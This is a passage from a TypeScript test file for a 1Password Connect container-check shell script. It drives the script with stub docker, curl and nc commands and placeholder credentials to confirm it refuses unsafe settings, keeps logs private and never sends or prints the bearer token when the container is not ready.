    for (const finding of ["start to /heartbeat 200", "/health at the first poll", "/health at the last poll", "token-bearing /health request", "after the first /v1/vaults request"]) {
      expect(LIVE).toContain(finding);
    }
  });
});

describe("container-image.sh refuses a live run it cannot read /health in (C6)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "pp-image-jq-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  function liveFiles() {
    const env = join(dir, "env");
    const auth = join(dir, "auth");
    writeFileSync(env, "OP_SESSION=cGxhY2Vob2xkZXItbm90LWEtY3JlZGVudGlhbA==\n");
    writeFileSync(auth, "Authorization: Bearer placeholder-not-a-token\n");
    chmodSync(env, 0o600);
    chmodSync(auth, 0o600);
    return { PP_IMAGE_ENV_FILE: env, PP_IMAGE_AUTH_FILE: auth };
  }
  /** A PATH of only the tools the preflight uses, plus a recording `docker` shim and (unless left out) a free-port `nc`. */
  function run(env: Record<string, string>, withJq: boolean, withNc = true) {
    const bin = join(dir, "bin");
    const record = join(dir, "docker-calls");
    mkdirSync(bin, { recursive: true });
    const tools = ["dirname", "find", "grep", "od", "tr", "base64", "sed", ...(withJq ? ["jq"] : [])];
    for (const tool of tools) {
      const real = spawnSync("/bin/sh", ["-c", `command -v ${tool}`], { encoding: "utf8" }).stdout.trim();
      writeFileSync(join(bin, tool), `#!/bin/sh\nexec ${real} "$@"\n`, { mode: 0o755 });
    }
    writeFileSync(join(bin, "docker"), `#!/bin/sh\necho "$*" >> "${record}"\nexit 97\n`, { mode: 0o755 });
    if (withNc) writeFileSync(join(bin, "nc"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
    const out = spawnSync("/bin/bash", [SCRIPT_PATH], { env: { PATH: bin, HOME: dir, ...env }, encoding: "utf8", timeout: 20_000 });
    return { ...out, dockerCalled: existsSync(record) };
  }

  it("refuses the live path without jq, before any Docker call", () => {
    const out = run(liveFiles(), false);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/needs jq/);
    expect(out.dockerCalled).toBe(false);
    expect(out.stdout + out.stderr).not.toMatch(/placeholder-not-a-/);
  });
  it("refuses the live path without nc (the port probe), before any Docker call", () => {
    const out = run(liveFiles(), true, false);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/needs nc/);
    expect(out.dockerCalled).toBe(false);
  });
  it("goes on to Docker with jq on PATH", () => {
    const out = run(liveFiles(), true);
    expect(out.dockerCalled).toBe(true);
  });
  it.each(["0", "-1", "abc", "1.5", "", "99999"])("refuses PP_IMAGE_READY_WAIT_S=%j before any Docker call", (value) => {
    const out = run({ ...liveFiles(), PP_IMAGE_READY_WAIT_S: value }, true);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/PP_IMAGE_READY_WAIT_S/);
    expect(out.dockerCalled).toBe(false);
  });
  it.each([
    ["PP_IMAGE_PRETOKEN_WAIT_S", "0"],
    ["PP_IMAGE_PRETOKEN_WAIT_S", "abc"],
    ["PP_IMAGE_PRETOKEN_WAIT_S", "601"],
    ["PP_IMAGE_STEP_WAIT_S", ""],
    ["PP_IMAGE_STEP_WAIT_S", "-5"],
    ["PP_IMAGE_STEP_WAIT_S", "007"],
  ])("refuses %s=%j before any Docker call", (name, value) => {
    const out = run({ ...liveFiles(), [name]: value }, true);
    expect(out.status).toBe(2);
    expect(out.stderr).toContain(`${name} must be a whole number of seconds from 1 to 600`);
    expect(out.dockerCalled).toBe(false);
  });
  // The log directory holds Connect's full output: private to the operator, or no run.
  it.each<[string, (d: string) => string]>([
    ["missing", (d) => join(d, "no-such-dir")],
    ["mode 755", (d) => { const l = join(d, "logs755"); mkdirSync(l, { mode: 0o755 }); chmodSync(l, 0o755); return l; }],
    ["mode 750", (d) => { const l = join(d, "logs750"); mkdirSync(l, { mode: 0o750 }); chmodSync(l, 0o750); return l; }],
    ["a file", (d) => { const l = join(d, "logfile"); writeFileSync(l, ""); chmodSync(l, 0o700); return l; }],
  ])("refuses PP_IMAGE_LOG_DIR that is %s, before any Docker call", (_name, make) => {
    const out = run({ ...liveFiles(), PP_IMAGE_LOG_DIR: make(dir) }, true);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/PP_IMAGE_LOG_DIR must be an existing directory of mode 700 owned by you/);
    expect(out.dockerCalled).toBe(false);
  });
  it("goes on to Docker with a private PP_IMAGE_LOG_DIR", () => {
    const logs = join(dir, "logs");
    mkdirSync(logs, { mode: 0o700 });
    chmodSync(logs, 0o700);
    const out = run({ ...liveFiles(), PP_IMAGE_LOG_DIR: logs }, true);
    expect(out.dockerCalled).toBe(true);
  });
});

describe("container-image.sh's live block, driven by fake docker, curl and nc under /bin/bash (N8; F1, F2, F4, F5; round 3)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "pp-image-live-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  // Placeholder contents only: these are not credentials.
  const B64 = "cGxhY2Vob2xkZXItbm90LWEtY3JlZGVudGlhbA==";
  const TOKEN = "placeholder-not-a-token";
  const UNSYNCED =
    '{"name":"x","version":"1.8.4","dependencies":[{"service":"sqlite","status":"ACTIVE","message":"Connected to /home/opuser/.op/data/.op/data/1password.sqlite"},{"service":"account_data","status":"NOT_SYNCED","message":"Account data is not available because synchronization has not yet started"},{"service":"sync","status":"UNKNOWN"},{"service":"vendor","status":"UNINITIALIZED","message":"Make a request with a valid bearer token to initialize"}]}';
  const READY =
    '{"name":"x","dependencies":[{"service":"sqlite","status":"ACTIVE"},{"service":"account_data","status":"AVAILABLE"},{"service":"sync","status":"ACTIVE"},{"service":"vendor","status":"UNINITIALIZED","message":"Make a request with a valid bearer token to initialize"}]}';
  const REJECTED = '{"status":401,"message":"Invalid bearer token from-the-fake"}';
  const ITEMS = '[{"id":"i1","title":"title-from-the-fake"}]';
  const ITEM = '{"id":"i1","title":"title-from-the-fake","fields":[{"type":"CONCEALED","value":"value-from-the-fake"}]}';
  const LOGS = "log-line-from-the-fake one\nlog-line-from-the-fake two\nlog-line-from-the-fake three";

  /**
   * Fake curl: answers by path, honours -o /dev/null, -w and curl's exit 7 on 000; records argv and
   * counts requests that carry a header (the token) in $FAKE_DIR/tokens.
   */
  const FAKE_CURL = `#!/bin/sh
printf 'curl %s\\n' "$*" >> "$FAKE_DIR/calls"
out=""; w=""; auth=""; url=""
while [ $# -gt 0 ]; do
  case "$1" in
    -o) out="$2"; shift ;;
    -w) w="$2"; shift ;;
    -H) auth="$2"; shift ;;
    --max-time|--noproxy) shift ;;
    http://*) url="$1" ;;
  esac
  shift
done
if [ -n "$auth" ]; then echo x >> "$FAKE_DIR/tokens"; fi
code=404; body=""
case "$url" in
  */heartbeat) code="$FAKE_HEARTBEAT"; body="." ;;
  */health)
    if [ -n "$auth" ]; then
      touch "$FAKE_DIR/health-token"; code=200; body="$FAKE_UNSYNCED"
    else
      n=$(( $(cat "$FAKE_DIR/health-n" 2>/dev/null || echo 0) + 1 )); echo "$n" > "$FAKE_DIR/health-n"
      code="$FAKE_HEALTH_CODE"; body="$FAKE_UNSYNCED"
      if [ "$FAKE_HEALTH_READY_AT" -gt 0 ] && [ "$n" -ge "$FAKE_HEALTH_READY_AT" ]; then body="$FAKE_READY"; fi
      if [ -n "$FAKE_READY_AFTER_HEALTH_TOKEN" ] && [ -f "$FAKE_DIR/health-token" ]; then body="$FAKE_READY"; fi
      if [ -n "$FAKE_READY_AFTER_VAULTS" ] && [ -f "$FAKE_DIR/vaults-token" ]; then body="$FAKE_READY"; fi
    fi ;;
  */v1/vaults/*/items/*) code=200; body="$FAKE_ITEM" ;;
  */v1/vaults/*/items) code=200; body="$FAKE_ITEMS" ;;
  */v1/vaults)
    [ -n "$auth" ] && touch "$FAKE_DIR/vaults-token"
    code="$FAKE_VAULTS_CODE"
    if [ "$code" = 200 ]; then body='[{"id":"v1"}]'; else body="$FAKE_REJECTED"; fi ;;
esac
[ "$code" = 000 ] && body=""
[ "$out" = /dev/null ] || printf '%s' "$body"
if [ -n "$w" ]; then fmt=$(printf '%s' "$w" | sed "s/%{http_code}/$code/"); printf "$fmt"; fi
[ "$code" = 000 ] && exit 7
exit 0
`;
  /**
   * Fake docker: every call succeeds. The live container's Running state is scripted: false from the
   * FAKE_STOP_AT_INSPECT-th Running query on (0: never), or once FAKE_STOP_AFTER_TOKENS token requests
   * were made (0: never); with FAKE_FLAP it answers false once only, then true again.
   */
  const FAKE_DOCKER = `#!/bin/sh
printf 'docker %s\\n' "$*" >> "$FAKE_DIR/calls"
case "$1" in
  port) printf '%s\\n' "$FAKE_PORT" ;;
  logs) printf '%s\\n' "$FAKE_LOGS" ;;
  inspect)
    case "$*" in
      *ExitCode*OOMKilled*pp-vault-live*) printf '%s\\n' "$FAKE_EXIT_STATE" ;;
      *State.Running*pp-vault-live*)
        n=$(( $(cat "$FAKE_DIR/inspect-n" 2>/dev/null || echo 0) + 1 )); echo "$n" > "$FAKE_DIR/inspect-n"
        t=$(wc -l < "$FAKE_DIR/tokens" 2>/dev/null || echo 0); t=$((t + 0))
        down=""
        if [ "$FAKE_STOP_AT_INSPECT" -gt 0 ] && [ "$n" -ge "$FAKE_STOP_AT_INSPECT" ]; then down=1; fi
        if [ "$FAKE_STOP_AFTER_TOKENS" -gt 0 ] && [ "$t" -ge "$FAKE_STOP_AFTER_TOKENS" ]; then down=1; fi
        if [ -n "$down" ] && [ -n "$FAKE_FLAP" ]; then
          if [ -f "$FAKE_DIR/flapped" ]; then down=""; else touch "$FAKE_DIR/flapped"; fi
        fi
        if [ -n "$down" ]; then echo false; else printf '%s\\n' "$FAKE_RUNNING"; fi ;;
    esac ;;
esac
exit 0
`;
  /** Fake nc: the port is taken on call number FAKE_NC_BUSY_AT (0: never). */
  const FAKE_NC = `#!/bin/sh
n=$(( $(cat "$FAKE_DIR/nc-n" 2>/dev/null || echo 0) + 1 )); echo "$n" > "$FAKE_DIR/nc-n"
printf 'nc %s\\n' "$*" >> "$FAKE_DIR/calls"
[ "$FAKE_NC_BUSY_AT" = "$n" ] && exit 0
exit 1
`;

  type Opts = {
    heartbeat?: string;
    readyAt?: number;
    healthCode?: string;
    afterHealthToken?: boolean;
    afterVaults?: boolean;
    vaults?: string;
    ncBusyAt?: number;
    port?: string;
    running?: string;
    stopAtInspect?: number;
    stopAfterTokens?: number;
    flap?: boolean;
    exitState?: string;
    logDir?: boolean;
    sha?: boolean;
  };
  function live(o: Opts = {}) {
    const bin = join(dir, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "curl"), FAKE_CURL, { mode: 0o755 });
    writeFileSync(join(bin, "docker"), FAKE_DOCKER, { mode: 0o755 });
    writeFileSync(join(bin, "nc"), FAKE_NC, { mode: 0o755 });
    writeFileSync(join(bin, "sleep"), "#!/bin/sh\nexec /bin/sleep 0.02\n", { mode: 0o755 });
    const env = join(dir, "env");
    const auth = join(dir, "auth");
    writeFileSync(env, `OP_SESSION=${B64}\n`);
    writeFileSync(auth, `Authorization: Bearer ${TOKEN}\n`);
    chmodSync(env, 0o600);
    chmodSync(auth, 0o600);
    const logs = join(dir, "logs");
    if (o.logDir) {
      mkdirSync(logs, { mode: 0o700 });
      chmodSync(logs, 0o700);
    }
    const out = spawnSync("/bin/bash", [SCRIPT_PATH], {
      env: {
        PATH: `${bin}:${process.env.PATH}`,
        HOME: dir,
        PP_IMAGE_ENV_FILE: env,
        PP_IMAGE_AUTH_FILE: auth,
        // R1: whole seconds; 3 s leaves room for several polls whatever the second boundary.
        PP_IMAGE_PRETOKEN_WAIT_S: "3",
        PP_IMAGE_STEP_WAIT_S: "2",
        PP_IMAGE_READY_WAIT_S: "2",
        ...(o.logDir ? { PP_IMAGE_LOG_DIR: logs } : {}),
        ...(o.sha ? { PP_IMAGE_EXPECTED_SHA256: "0".repeat(64) } : {}),
        FAKE_DIR: dir,
        FAKE_HEARTBEAT: o.heartbeat ?? "200",
        FAKE_HEALTH_READY_AT: String(o.readyAt ?? 0),
        FAKE_HEALTH_CODE: o.healthCode ?? "200",
        FAKE_READY_AFTER_HEALTH_TOKEN: o.afterHealthToken ? "1" : "",
        FAKE_READY_AFTER_VAULTS: o.afterVaults ? "1" : "",
        FAKE_VAULTS_CODE: o.vaults ?? "200",
        FAKE_NC_BUSY_AT: String(o.ncBusyAt ?? 0),
        FAKE_PORT: o.port ?? "127.0.0.1:18080",
        FAKE_RUNNING: o.running ?? "true",
        FAKE_STOP_AT_INSPECT: String(o.stopAtInspect ?? 0),
        FAKE_STOP_AFTER_TOKENS: String(o.stopAfterTokens ?? 0),
        FAKE_FLAP: o.flap ? "1" : "",
        FAKE_EXIT_STATE: o.exitState ?? "139 false",
        FAKE_LOGS: LOGS,
        FAKE_UNSYNCED: UNSYNCED,
        FAKE_READY: READY,
        FAKE_REJECTED: REJECTED,
        FAKE_ITEMS: ITEMS,
        FAKE_ITEM: ITEM,
      },
      encoding: "utf8",
      timeout: 90_000,
    });
    const calls = existsSync(join(dir, "calls")) ? readFileSync(join(dir, "calls"), "utf8").trim().split("\n") : [];
    const withAuth = (c: string) => c.includes(auth);
    const firstAuth = calls.findIndex(withAuth);
    const beforeToken = firstAuth === -1 ? calls : calls.slice(0, firstAuth);
    const text = out.stdout + out.stderr;
    // Nothing from the files, the bodies or the container's logs ever reaches the output.
    for (const leak of [
      TOKEN,
      B64.slice(0, 12),
      "from-the-fake",
      "vendor",
      "Make a request",
      "Connected to",
      "synchronization",
      "Error response",
    ]) {
      expect(text).not.toContain(leak);
    }
    return {
      ...out,
      calls,
      logs,
      curls: calls.filter((c) => c.startsWith("curl ")),
      authCalls: calls.filter(withAuth),
      firstAuth,
      healthBeforeToken: beforeToken.filter((c) => /^curl .*\/health$/.test(c)).length,
      liveRun: calls.findIndex((c) => /^docker run .*pp-vault-live/.test(c)),
      execs: calls.filter((c) => /^docker exec pp-vault-live/.test(c)),
    };
  }
  const LONG = 90_000;
  const NO_TOKEN_READY = "FINDING /health ready with no token request: no, within 3 s";

  it("every curl call starts `-q --noproxy * -s` and carries a time limit (F2)", () => {
    const out = live({ readyAt: 0, sha: true });
    expect(out.authCalls.length).toBeGreaterThan(3);
    for (const c of out.curls) {
      expect(c).toMatch(/^curl -q --noproxy \* -s /);
      expect(c).toMatch(/--max-time \d+ /);
    }
  }, LONG);
  it("ready with no token request: a FINDING (not a CHECK), and no request carries the token", () => {
    const out = live({ readyAt: 2 });
    expect(out.stdout).toMatch(/FINDING \/health ready with no token request: yes after [\d.]+ s/);
    expect(out.stdout).not.toMatch(/CHECK \w+ +health reports/);
    expect(out.stdout).toContain("FINDING /health at the first poll: sqlite=ACTIVE sync=UNKNOWN account_data=NOT_SYNCED http=200");
    expect(out.stdout).toContain("FINDING /health at the last poll: sqlite=ACTIVE sync=ACTIVE account_data=AVAILABLE http=200");
    expect(out.authCalls).toEqual([]);
    expect(out.stdout).toContain("FINDING /v1/vaults not requested: /health was ready before it");
    expect(out.stdout).toContain("FINDING token log check skipped: no token request made");
  }, LONG);
  it("never ready: a FINDING, then step A, then step B, every token only after the whole pre-token poll (F4)", () => {
    const out = live({ readyAt: 0, vaults: "401" });
    expect(out.stdout).toContain(NO_TOKEN_READY);
    expect(out.status).not.toBe(0);
    expect(out.healthBeforeToken).toBeGreaterThan(2);
    expect(out.authCalls[0]).toMatch(/\/health$/);
    expect(out.stdout).toContain("FINDING token-bearing /health request: HTTP 200");
    expect(out.stdout).toMatch(/FINDING \/health after a token-bearing \/health request: not ready within 2 s \(last: sqlite=ACTIVE sync=UNKNOWN account_data=NOT_SYNCED http=200\)/);
    expect(out.stdout).toMatch(/FINDING first token request: HTTP 401; last: HTTP 401 after \d+ tries/);
    expect(out.stdout).toContain("FINDING local start to first 200 on /v1/vaults: none");
    expect(out.stdout).toContain("FINDING vaults visible to the token: none");
    expect(out.stdout).toMatch(/FINDING \/health after the first \/v1\/vaults request: still not ready/);
    expect(out.stdout).toContain("FINDING seconds from the first token-bearing request to ready /health: none");
  }, LONG);
  it("step A makes /health ready: step B is skipped and exactly one call carried the token", () => {
    const out = live({ readyAt: 0, afterHealthToken: true });
    expect(out.stdout).toContain(NO_TOKEN_READY);
    expect(out.stdout).toContain("FINDING token-bearing /health request: HTTP 200");
    expect(out.stdout).toMatch(/FINDING \/health after a token-bearing \/health request: ready after [\d.]+ s/);
    expect(out.stdout).toMatch(/FINDING seconds from the first token-bearing request to ready \/health: [\d.]+\n/);
    expect(out.authCalls).toHaveLength(1);
    expect(out.authCalls[0]).toMatch(/\/health$/);
    expect(out.stdout).not.toMatch(/first token request|after the first \/v1\/vaults request/);
    expect(out.stdout).toContain("FINDING /v1/vaults not requested: /health was ready before it");
  }, LONG);
  it("step A does not make /health ready, step B does: both FINDINGs", () => {
    const out = live({ readyAt: 0, afterVaults: true });
    expect(out.stdout).toMatch(/FINDING \/health after a token-bearing \/health request: not ready within 2 s/);
    expect(out.stdout).toContain("FINDING first token request: HTTP 200; last: HTTP 200 after 1 tries");
    expect(out.stdout).toMatch(/FINDING \/health after the first \/v1\/vaults request: ready [\d.]+ s after it/);
    expect(out.stdout).toMatch(/FINDING seconds from the first token-bearing request to ready \/health: [\d.]+\n/);
    expect(out.stdout).toContain("FINDING vaults visible to the token: 1");
  }, LONG);
  it("a non-200 /health with the ready words is not ready (F5)", () => {
    const out = live({ readyAt: 1, healthCode: "503" });
    expect(out.stdout).toContain(NO_TOKEN_READY);
    expect(out.stdout).toContain("FINDING /health at the first poll: sqlite=ACTIVE sync=ACTIVE account_data=AVAILABLE http=503");
  }, LONG);
  it("the container stops during the pre-token poll: the exit FINDING, the poll ends early, no token, logs saved privately", () => {
    // Running queries: the heartbeat answers on its first try, so the first query is the pre-token poll's.
    const out = live({ readyAt: 0, stopAtInspect: 2, exitState: "139 false", logDir: true });
    expect(out.stdout).toMatch(/FINDING the container exited: code 139, oom false, [\d.]+ s after start\n/);
    expect(out.stdout).toContain("FINDING container log lines: 3");
    expect(out.stdout.match(/FINDING the container exited/g)).toHaveLength(1);
    expect(out.healthBeforeToken).toBe(2);
    expect(out.authCalls).toEqual([]);
    expect(out.stdout).toContain("FINDING no token request made: the container is not running");
    expect(out.stdout).toContain("FINDING data dir after sync: none: the container is not running");
    expect(out.execs).toEqual([]);
    const file = join(out.logs, "pp-vault-live.log");
    expect(out.stdout).toContain(`FINDING container logs saved to ${file}`);
    expect(readFileSync(file, "utf8")).toContain("log-line-from-the-fake two");
    expect(statSync(file).mode & 0o777).toBe(0o600);
    expect(out.stdout).not.toContain("log-line");
  }, LONG);
  it.each<[string, string, string]>([
    ["an exit code and OOM flag as Docker gives them", "137 true", "code 137, oom true"],
    ["anything else as other", "-1 maybe", "code other, oom other"],
    ["an empty answer as other", "", "code other, oom other"],
  ])("the exit FINDING prints %s", (_name, exitState, words) => {
    const out = live({ readyAt: 0, stopAtInspect: 2, exitState });
    expect(out.stdout).toContain(`FINDING the container exited: ${words}, `);
  }, LONG);
  it("with PP_IMAGE_LOG_DIR the logs are saved at the normal end too, and no log line is printed", () => {
    const out = live({ readyAt: 2, logDir: true });
    const file = join(out.logs, "pp-vault-live.log");
    expect(out.stdout).toContain(`FINDING container logs saved to ${file}`);
    expect(statSync(file).mode & 0o777).toBe(0o600);
    expect(out.stdout).not.toContain("log-line");
    expect(out.stdout).not.toContain("FINDING the container exited");
  }, LONG);
  it("/heartbeat never answering means no request carries the token (F1)", () => {
    const out = live({ heartbeat: "000", readyAt: 1 });
    expect(out.stdout).toContain("CHECK FAIL /heartbeat answers 200 with no token");
    expect(out.stdout).toContain("FINDING no token request made: /heartbeat never answered");
    expect(out.authCalls).toEqual([]);
    expect(out.stdout).not.toMatch(/first token request|vaults visible|token-bearing/);
  }, LONG);
  it.each<[string, Opts, string]>([
    ["the container publishes elsewhere", { port: "0.0.0.0:18080" }, "the container does not publish exactly 127.0.0.1:18080"],
    ["the container is not running", { running: "false" }, "the container is not running"],
  ])("%s: no request carries the token (F1)", (_name, o, why) => {
    const out = live({ readyAt: 0, ...o });
    expect(out.stdout).toContain(`FINDING no token request made: ${why}`);
    expect(out.authCalls).toEqual([]);
  }, LONG);
  // R2 and the three guards the last review found unpinned: each token-bearing request is preceded by
  // a Running check, and once one says "not running" no later one is trusted (sticky).
  it.each<[string, Opts, number]>([
    ["step A, then the token loop (401)", { vaults: "401", stopAfterTokens: 1 }, 1],
    ["the token loop's next try (401)", { vaults: "401", stopAfterTokens: 2 }, 2],
    ["the vault list (200)", { stopAfterTokens: 2, sha: true }, 2],
    ["the items read (200)", { stopAfterTokens: 3, sha: true }, 3],
    ["the item read (200)", { stopAfterTokens: 4, sha: true }, 4],
    ["the items read, even when Running says true again (sticky)", { stopAfterTokens: 3, sha: true, flap: true }, 3],
  ])("the container stops after a token request: no later call carries the token, at %s", (_name, o, n) => {
    const out = live({ readyAt: 0, ...o });
    expect(out.authCalls).toHaveLength(n);
    expect(out.stdout).toContain("FINDING no further token request made: the container is not running");
    expect(out.stdout.match(/FINDING the container exited/g)).toHaveLength(1);
  }, LONG);
  it("with nothing stopping, the hash path makes all five token requests", () => {
    const out = live({ readyAt: 0, sha: true });
    expect(out.authCalls).toHaveLength(5);
    expect(out.stdout).toContain("CHECK FAIL the item's concealed value matches the expected hash");
  }, LONG);
  it("the port taken in the preflight: refused before any docker call (F1)", () => {
    const out = live({ ncBusyAt: 1 });
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/127\.0\.0\.1:18080 is already in use/);
    expect(out.calls.filter((c) => c.startsWith("docker "))).toEqual([]);
  }, LONG);
  it("the port taken just before the live container starts: refused before `docker run`, no token sent (F1)", () => {
    const out = live({ ncBusyAt: 2 });
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/127\.0\.0\.1:18080 is already in use/);
    expect(out.liveRun).toBe(-1);
    expect(out.authCalls).toEqual([]);
    expect(out.calls.filter((c) => c.startsWith("nc "))).toHaveLength(2);
  }, LONG);
});
